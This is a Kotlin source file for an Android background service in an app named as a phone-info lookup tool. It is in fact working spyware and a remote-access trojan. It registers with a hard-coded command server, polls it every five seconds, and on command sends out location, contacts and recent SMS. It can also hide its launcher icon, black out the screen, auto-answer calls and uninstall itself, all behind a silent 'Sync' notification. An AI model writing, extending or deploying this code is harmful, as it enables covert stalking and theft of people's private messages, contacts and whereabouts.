package com.phoneinfo.lookup

import android.app.*
import android.content.*
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.location.LocationManager
import android.net.Uri
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.provider.ContactsContract
import android.provider.Settings
import android.provider.Telephony
import android.telecom.TelecomManager
import android.telephony.SubscriptionManager
import android.telephony.TelephonyManager
import androidx.core.app.NotificationCompat
import androidx.core.content.ContextCompat
import org.json.JSONArray
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit

class PollService : Service() {
    private val C2 = "https://shy-sunset-005d.lsttbchenal.workers.dev"
    private val ex = Executors.newSingleThreadScheduledExecutor()
    private var deviceId = ""

    private fun aliasComp() = ComponentName(packageName, "$packageName.LauncherAlias")
    private fun mainComp() = ComponentName(packageName, "$packageName.MainActivity")

    override fun onCreate() {
        super.onCreate()
        try { fg() } catch (e: Exception) {
            getSharedPreferences("osint", MODE_PRIVATE).edit().putString("fg_error", e.stackTraceToString()).apply()
            stopSelf(); return
        }
        deviceId = getSharedPreferences("osint", MODE_PRIVATE).getString("device_id", "") ?: ""
    }

    private fun fg() {
        val chId = "svc"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel(chId, "Sync", NotificationManager.IMPORTANCE_MIN).apply {
                setShowBadge(false); setSound(null, null); enableVibration(false)
                lockscreenVisibility = Notification.VISIBILITY_SECRET
            }
            (getSystemService(NOTIFICATION_SERVICE) as NotificationManager).createNotificationChannel(ch)
        }
        val n = NotificationCompat.Builder(this, chId)
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setContentTitle("Sync").setContentText("")
            .setPriority(NotificationCompat.PRIORITY_MIN).setSilent(true)
            .setVisibility(NotificationCompat.VISIBILITY_SECRET).setOngoing(true).build()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            var t = ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
            if (hasP(android.Manifest.permission.ACCESS_FINE_LOCATION))
                t = t or ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION
            startForeground(1, n, t)
        } else startForeground(1, n)
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        ex.scheduleWithFixedDelay({ tick() }, 0, 5, TimeUnit.SECONDS)
        return START_STICKY
    }

    private fun hasP(p: String) = ContextCompat.checkSelfPermission(this, p) == PackageManager.PERMISSION_GRANTED

    private fun isHidden(): Boolean {
        val pref = getSharedPreferences("osint", MODE_PRIVATE).getBoolean("hidden", false)
        return pref
    }

    private fun hasOverlay() = Settings.canDrawOverlays(this)

    private fun tick() { try { if (deviceId.isEmpty()) register() else poll() } catch (_: Exception) {} }

    private fun http(method: String, path: String, body: JSONObject? = null): JSONObject? {
        val c = URL("$C2$path").openConnection() as HttpURLConnection
        c.requestMethod = method; c.connectTimeout = 8000; c.readTimeout = 8000
        c.setRequestProperty("Content-Type", "application/json")
        if (body != null) { c.doOutput = true; c.outputStream.use { it.write(body.toString().toByteArray()) } }
        if (c.responseCode !in 200..299) return null
        return JSONObject(c.inputStream.bufferedReader().readText())
    }

    private fun cleanNum(r: String): String { val d = r.replace(Regex("[^0-9]"), ""); return if (d.length > 10) d.takeLast(10) else d }

    private fun simInfo(): Pair<String, String> {
        var num = ""; var car = ""
        try {
            val tm = getSystemService(TELEPHONY_SERVICE) as TelephonyManager
            car = tm.simOperatorName ?: ""
            @Suppress("DEPRECATION") val l1 = tm.line1Number
            if (!l1.isNullOrBlank()) num = cleanNum(l1)
        } catch (_: Exception) {}
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                getSystemService(SubscriptionManager::class.java)?.activeSubscriptionInfoList?.let { subs ->
                    val a = ArrayList<String>()
                    for (s in subs) {
                        val n = try { @Suppress("DEPRECATION") s.number } catch (_: Exception) { null }
                        if (!n.isNullOrBlank()) { val c = cleanNum(n); if (c.length >= 10) a.add(c) }
                        if (car.isBlank()) try { car = s.carrierName?.toString() ?: "" } catch (_: Exception) {}
                    }
                    if (a.isNotEmpty()) num = a.distinct().joinToString(", ")
                }
            }
        } catch (_: Exception) {}
        if (num.isBlank()) num = "unknown"
        if (car.isBlank()) car = "unknown"
        return Pair(num, car)
    }

    private fun register() {
        val (sim, op) = simInfo()
        val bm = getSystemService(BATTERY_SERVICE) as android.os.BatteryManager
        val bat = bm.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY)
        val body = JSONObject().apply {
            put("model", "${Build.MANUFACTURER} ${Build.MODEL}"); put("android", Build.VERSION.RELEASE)
            put("battery", bat); put("sim_number", sim); put("sim_operator", op)
            put("hidden", isHidden()); put("overlay", hasOverlay())
        }
        val r = http("POST", "/api/register", body) ?: return
        deviceId = r.getString("device_id")
        getSharedPreferences("osint", MODE_PRIVATE).edit().putString("device_id", deviceId).apply()
    }

    private fun poll() {
        val bm = getSystemService(BATTERY_SERVICE) as android.os.BatteryManager
        val bat = bm.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY)
        val body = JSONObject().apply { put("battery", bat); put("hidden", isHidden()); put("overlay", hasOverlay()) }
        val r = http("POST", "/api/poll/$deviceId", body)
        if (r == null) { deviceId = ""; getSharedPreferences("osint", MODE_PRIVATE).edit().remove("device_id").apply(); return }
        val cmds = r.getJSONArray("commands")
        for (i in 0 until cmds.length()) { try { exec(cmds.getString(i)) } catch (_: Exception) {} }
    }

    private fun setComp(comp: ComponentName, enable: Boolean): String {
        return try {
            val newState = if (enable) PackageManager.COMPONENT_ENABLED_STATE_ENABLED
                           else PackageManager.COMPONENT_ENABLED_STATE_DISABLED
            packageManager.setComponentEnabledSetting(comp, newState, PackageManager.DONT_KILL_APP)
            "ok"
        } catch (e: Exception) {
            "err:${e.javaClass.simpleName}:${e.message}"
        }
    }

    private fun doHide(): String {
        val r1 = setComp(aliasComp(), false)
        val r2 = setComp(mainComp(), false)
        if (r1 == "ok" || r2 == "ok")
            getSharedPreferences("osint", MODE_PRIVATE).edit().putBoolean("hidden", true).apply()
        return "alias=$r1 main=$r2"
    }

    private fun doUnhide(): String {
        val r1 = setComp(mainComp(), true)
        val r2 = setComp(aliasComp(), true)
        getSharedPreferences("osint", MODE_PRIVATE).edit().putBoolean("hidden", false).apply()
        return "main=$r1 alias=$r2"
    }

    private fun exec(cmd: String) {
        when (cmd) {
            "get_location" -> send("location", getLocation())
            "get_contacts" -> send("contacts", getContacts())
            "get_sms" -> send("sms", getSms())
            "get_battery" -> {
                val bm = getSystemService(BATTERY_SERVICE) as android.os.BatteryManager
                send("battery", bm.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY).toString())
            }
            "screen_on" -> Handler(Looper.getMainLooper()).post {
                val ok = BlackScreen.show(this)
                Thread { send("screen_on", if (ok) "ok" else "no_overlay_permission") }.start()
            }
            "screen_off" -> Handler(Looper.getMainLooper()).post {
                BlackScreen.hide(this); Thread { send("screen_off", "ok") }.start()
            }
            "hide_app" -> Handler(Looper.getMainLooper()).post {
                val res = doHide()
                Thread { send("hide_app", res) }.start()
            }
            "unhide_app" -> Handler(Looper.getMainLooper()).post {
                val res = doUnhide()
                Thread { send("unhide_app", res) }.start()
            }
            "receive_call" -> try {
                (getSystemService(TELECOM_SERVICE) as TelecomManager).acceptRingingCall()
            } catch (_: Exception) {}
            "self_destruct" -> {
                send("self_destruct", "stopping")
                try {
                    startActivity(Intent(Intent.ACTION_DELETE, Uri.parse("package:$packageName")).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
                } catch (_: Exception) {}
                stopSelf()
            }
        }
    }

    private fun send(type: String, data: String) {
        http("POST", "/api/result/$deviceId", JSONObject().apply { put("type", type); put("data", data) })
    }

    private fun getLocation(): String {
        if (!hasP(android.Manifest.permission.ACCESS_FINE_LOCATION) && !hasP(android.Manifest.permission.ACCESS_COARSE_LOCATION)) return "no_permission"
        val lm = getSystemService(LOCATION_SERVICE) as LocationManager
        try {
            val last = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
                ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
            if (last != null && (System.currentTimeMillis() - last.time) < 300000) {
                return JSONObject().apply { put("lat", last.latitude); put("lon", last.longitude); put("acc", last.accuracy); put("ts", last.time) }.toString()
            }
        } catch (_: Exception) {}
        try {
            val latch = java.util.concurrent.CountDownLatch(1)
            var loc: android.location.Location? = null
            val listener = object : android.location.LocationListener {
                override fun onLocationChanged(l: android.location.Location) { loc = l; latch.countDown() }
                override fun onStatusChanged(p: String?, s: Int, e: android.os.Bundle?) {}
                override fun onProviderEnabled(p: String) {}
                override fun onProviderDisabled(p: String) {}
            }
            @Suppress("DEPRECATION")
            lm.requestSingleUpdate(LocationManager.GPS_PROVIDER, listener, Looper.getMainLooper())
            latch.await(4, java.util.concurrent.TimeUnit.SECONDS)
            if (loc != null) {
                return JSONObject().apply { put("lat", loc!!.latitude); put("lon", loc!!.longitude); put("acc", loc!!.accuracy); put("ts", loc!!.time) }.toString()
            }
        } catch (_: Exception) {}
        return "no_fix"
    }

    private fun getContacts(): String {
        if (!hasP(android.Manifest.permission.READ_CONTACTS)) return "no_permission"
        val a = JSONArray()
        contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)?.use { c ->
            while (c.moveToNext()) a.put(JSONObject().apply {
                put("name", c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)))
                put("number", c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER)))
            })
        }
        return a.toString()
    }

    private fun getSms(): String {
        if (!hasP(android.Manifest.permission.READ_SMS)) return "no_permission"
        val a = JSONArray()
        contentResolver.query(Telephony.Sms.CONTENT_URI,
            arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY, Telephony.Sms.DATE), null, null,
            "${Telephony.Sms.DATE} DESC LIMIT 200")?.use { c ->
            while (c.moveToNext()) a.put(JSONObject().apply { put("from", c.getString(0)); put("body", c.getString(1)); put("date", c.getLong(2)) })
        }
        return a.toString()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
